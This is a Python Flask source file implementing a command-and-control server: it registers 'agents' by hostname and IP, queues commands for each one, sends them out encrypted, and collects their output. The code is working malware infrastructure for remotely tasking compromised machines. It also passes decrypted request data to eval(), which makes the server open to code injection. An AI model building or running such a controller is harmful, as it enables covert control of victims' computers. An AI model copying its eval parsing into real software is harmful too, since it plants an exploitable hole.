
from flask import Flask, request, jsonify
import sqlite3, datetime
from crypto_helper import encrypt, decrypt

app = Flask(__name__)

def init_db():
    conn = sqlite3.connect('c2.db')
    conn.execute('''CREATE TABLE IF NOT EXISTS agents
        (id TEXT PRIMARY KEY, hostname TEXT, ip TEXT, last_seen TEXT)''')
    conn.execute('''CREATE TABLE IF NOT EXISTS tasks
        (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_id TEXT,
         command TEXT, status TEXT DEFAULT 'pending', output TEXT)''')
    conn.commit()
    conn.close()

@app.route('/api/checkin', methods=['POST'])
def checkin():
    encrypted_data = request.data.decode('utf-8') # Agent sends raw base64
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json) # Simple parsing for now
        conn = sqlite3.connect('c2.db')
        conn.execute('INSERT OR REPLACE INTO agents VALUES (?,?,?,?)',
            (data['id'], data['hostname'], request.remote_addr,
             datetime.datetime.now().isoformat()))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception as e:
        return "Error", 400

@app.route('/api/task/<agent_id>', methods=['GET'])
def get_task(agent_id):
    conn = sqlite3.connect('c2.db')
    row = conn.execute(
        "SELECT id, command FROM tasks WHERE agent_id=? AND status='pending' LIMIT 1",
        (agent_id,)).fetchone()
    if row:
        conn.execute("UPDATE tasks SET status='sent' WHERE id=?", (row[0],))
        conn.commit()
        conn.close()
        # Send encrypted task
        payload = f'{{"task_id": {row[0]}, "command": "{row[1]}"}}'
        return encrypt(payload)
    conn.close()
    return encrypt('{"task_id": null}')

@app.route('/api/result', methods=['POST'])
def result():
    encrypted_data = request.data.decode('utf-8')
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json)
        conn = sqlite3.connect('c2.db')
        conn.execute("UPDATE tasks SET status='completed', output=? WHERE id=?",
            (data['output'], data['task_id']))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception as e:
        return "Error", 400

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=5000)
